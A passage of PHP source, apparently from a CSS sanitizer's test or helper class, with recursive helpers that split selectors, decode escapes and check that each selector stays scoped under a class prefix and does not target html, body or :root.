                    $expanded = ':is(' . $parentSel . ') ' . $branch;
                }
                $expandedList[] = $expanded;
                $out[] = $expanded;
            }

            if (str_contains($body, '{')) {
                $sub = self::refExtractLeafSelectors($body, implode(', ', $expandedList));
                if ($sub === null) {
                    return null;
                }
                array_push($out, ...$sub);
            }
        }

        return $out;
    }

    private static function refCheckFlatSelector(string $selector, string $prefix, int $depth = 0): bool
    {
        if ($depth > 16) {
            return false;
        }
        $selector = trim($selector);
        if ($selector === '' || self::refContainsAmpOutsideBrackets($selector)) {
            return false;
        }

        // Decode CSS hex escapes in class/ident names outside strings for independent verification.
        $decoded = self::refDecodeSimpleEscapes($selector);

        // Reject any unprefixed class anywhere outside attribute brackets.
        $noBrackets = (string) preg_replace('/\[[^\]]*\]/', '[]', $decoded);
        if (preg_match_all('/\.([a-zA-Z0-9_-]+)/', $noBrackets, $cm)) {
            foreach ($cm[1] as $cls) {
                if (!str_starts_with($cls, $prefix)) {
                    return false;
                }
            }
        }

        $segments = self::refSplitComplexSegments($decoded);
        if ($segments === null || $segments === []) {
            return false;
        }

        $scoped = false;
        $lastScoped = false;
        $lastComp = '';
        foreach ($segments as $idx => [$comb, $comp]) {
            $compScoped = self::refIsCompoundScoped($comp, $prefix, $depth);
            if ($idx === 0) {
                if ($comb !== '') {
                    return false;
                }
                $scoped = $compScoped;
            } elseif ($comb === '+' || $comb === '~') {
                $scoped = $compScoped;
            } else {
                $scoped = $scoped || $compScoped;
            }
            $lastScoped = $compScoped;
            $lastComp = $comp;
        }

        if (!$lastScoped && self::refCompoundTargetsDocRoot($lastComp, $prefix, $depth)) {
            return false;
        }

        return $scoped;
    }

    private static function refIsCompoundScoped(string $comp, string $prefix, int $depth): bool
    {
        // Strip bracketed attrs and top-level pseudo-function args to inspect direct classes.
        $topOnly = self::refStripParensAndBrackets($comp);
        if (preg_match_all('/\.([a-zA-Z0-9_-]+)/', $topOnly, $m)) {
            foreach ($m[1] as $cls) {
                if (str_starts_with($cls, $prefix)) {
                    return true;
                }
            }
        }

        // Check top-level :is(...) and :where(...) — ALL branches must be scoped.
        foreach (self::refExtractTopPseudoFuncs($comp) as [$fn, $args]) {
            if ($fn !== 'is' && $fn !== 'where') {
                continue;
            }
            $branches = self::refSplitTopComma($args);
            if ($branches === []) {
                continue;
            }
            $all = true;
            foreach ($branches as $b) {
                if (trim($b) === '' || !self::refCheckFlatSelector($b, $prefix, $depth + 1)) {
                    $all = false;
                    break;
                }
            }
            if ($all) {
                return true;
            }
        }

        return false;
    }

    private static function refCompoundTargetsDocRoot(string $comp, string $prefix, int $depth): bool
    {
        if ($depth > 16) {
            return true;
        }
        $topOnly = strtolower(self::refStripParensAndBrackets($comp));
        if (preg_match('/(?:^|\|)(?:html|body)(?![a-z0-9_-])/', $topOnly) === 1 || preg_match('/:root(?![a-z0-9_-])/', $topOnly) === 1) {
            return true;
        }
        foreach (self::refExtractTopPseudoFuncs($comp) as [$fn, $args]) {
            if (in_array($fn, ['is', 'where', 'matches', '-webkit-any', '-moz-any'], true)) {
                foreach (self::refSplitTopComma($args) as $b) {
                    $segs = self::refSplitComplexSegments(trim($b));
                    if ($segs === null || $segs === []) {
                        return true;
                    }
                    $lastComp = $segs[count($segs) - 1][1];
                    if (!self::refIsCompoundScoped($lastComp, $prefix, $depth + 1) && self::refCompoundTargetsDocRoot($lastComp, $prefix, $depth + 1)) {
                        return true;
                    }
                }
            }
        }
        return false;
    }

    /**
     * @return list<string>
     */
    private static function refSplitTopComma(string $s): array
    {
        $parts = [];
        $cur = '';
        $p = 0;
        $b = 0;
        $len = strlen($s);
        for ($i = 0; $i < $len; $i++) {
            $c = $s[$i];
            if ($c === '(') {
                $p++;
            } elseif ($c === ')' && $p > 0) {
                $p--;
            } elseif ($c === '[') {
                $b++;
            } elseif ($c === ']' && $b > 0) {
                $b--;
            } elseif ($c === ',' && $p === 0 && $b === 0) {
                $parts[] = $cur;
                $cur = '';
                continue;
            }
            $cur .= $c;
        }
        $parts[] = $cur;
        return $parts;
    }

    /**
     * @return list<array{0: string, 1: string}>|null
     */
    private static function refSplitComplexSegments(string $s): ?array
    {
        $segs = [];
        $cur = '';
        $curComb = '';
        $nextComb = '';
        $p = 0;
        $b = 0;
        $len = strlen($s);
        for ($i = 0; $i < $len; $i++) {
            $c = $s[$i];
            if ($p === 0 && $b === 0) {
                if (ctype_space($c)) {
                    if ($cur !== '' && $nextComb === '') {
                        $nextComb = ' ';
                    }
                    continue;
                }
                if ($c === '>' || $c === '+' || $c === '~') {
                    if ($cur === '') {
                        return null;
                    }
                    $segs[] = [$curComb, $cur];
                    $cur = '';
                    $curComb = '';
                    $nextComb = $c;
                    continue;
                }
                if ($nextComb !== '') {
                    if ($cur !== '') {
                        $segs[] = [$curComb, $cur];
                        $cur = '';
                    }
                    $curComb = $nextComb;
                    $nextComb = '';
                }
            }
            if ($c === '(') {
                $p++;
            } elseif ($c === ')' && $p > 0) {
                $p--;
            } elseif ($c === '[') {
                $b++;
            } elseif ($c === ']' && $b > 0) {
                $b--;
            }
            $cur .= $c;
        }
        if ($cur !== '') {
            $segs[] = [$curComb, $cur];
        } elseif ($nextComb !== '' && $nextComb !== ' ') {
            return null;
        }
        return ($p === 0 && $b === 0 && $segs !== []) ? $segs : null;
    }

    private static function refContainsAmpOutsideBrackets(string $s): bool
    {
        $b = 0;
        $len = strlen($s);
        for ($i = 0; $i < $len; $i++) {
            $c = $s[$i];
            if ($c === '[') {
                $b++;
            } elseif ($c === ']' && $b > 0) {
                $b--;
            } elseif ($b === 0 && $c === '&') {
                return true;
            }
        }
        return false;
    }

    private static function refReplaceAmpOutsideBrackets(string $s, string $rep): string
    {
        $out = '';
        $b = 0;
        $len = strlen($s);
        for ($i = 0; $i < $len; $i++) {
            $c = $s[$i];
            if ($c === '[') {
                $b++;
            } elseif ($c === ']' && $b > 0) {
                $b--;
            } elseif ($b === 0 && $c === '&') {
                $out .= $rep;
                continue;
            }
            $out .= $c;
        }
        return $out;
    }

    private static function refStripParensAndBrackets(string $s): string
    {
        $out = '';
        $p = 0;
        $b = 0;
        $len = strlen($s);
        for ($i = 0; $i < $len; $i++) {
            $c = $s[$i];
            if ($c === '(') {
                $p++;
                continue;
            }
            if ($c === ')' && $p > 0) {
                $p--;
                continue;
            }
            if ($c === '[') {
                $b++;
                continue;
            }
            if ($c === ']' && $b > 0) {
                $b--;
                continue;
            }
            if ($p === 0 && $b === 0) {
                $out .= $c;
            }
        }
        return $out;
    }

    /**
     * @return list<array{0: string, 1: string}>
     */
    private static function refExtractTopPseudoFuncs(string $comp): array
    {
        $out = [];
        $len = strlen($comp);
        $i = 0;
        $b = 0;
        while ($i < $len) {
            $c = $comp[$i];
            if ($c === '[') {
                $b++;
                $i++;
                continue;
            }
            if ($c === ']' && $b > 0) {
                $b--;
                $i++;
                continue;
            }
            if ($b === 0 && $c === ':' && ($i === 0 || $comp[$i - 1] !== ':') && $i + 1 < $len && $comp[$i + 1] !== ':') {
                if (preg_match('/^:([a-zA-Z_-]+)\(/', substr($comp, $i), $m) === 1) {
                    $fn = strtolower($m[1]);
                    $argStart = $i + strlen($m[0]);
                    $depth = 1;
                    $j = $argStart;
                    while ($j < $len && $depth > 0) {
                        if ($comp[$j] === '(') {
                            $depth++;
                        } elseif ($comp[$j] === ')') {
                            $depth--;
                        }
                        $j++;
                    }
                    $out[] = [$fn, substr($comp, $argStart, $j - $argStart - 1)];
                    $i = $j;
                    continue;
                }
            }
            $i++;
        }
        return $out;
    }

    private static function refDecodeSimpleEscapes(string $s): string
    {
        return (string) preg_replace_callback(
            '/\\\\([0-9a-fA-F]{1,6})[ \t]?/',
            static fn (array $m): string => (string) mb_chr((int) hexdec($m[1]), 'UTF-8'),
            $s
        );
    }

    /**
     * @param list<SanitizerFinding> $findings
     */
    private function findByType(array $findings, string $type): ?SanitizerFinding
    {
        foreach ($findings as $finding) {
            if ($finding->type === $type) {
                return $finding;
            }
        }
        return null;
    }
}
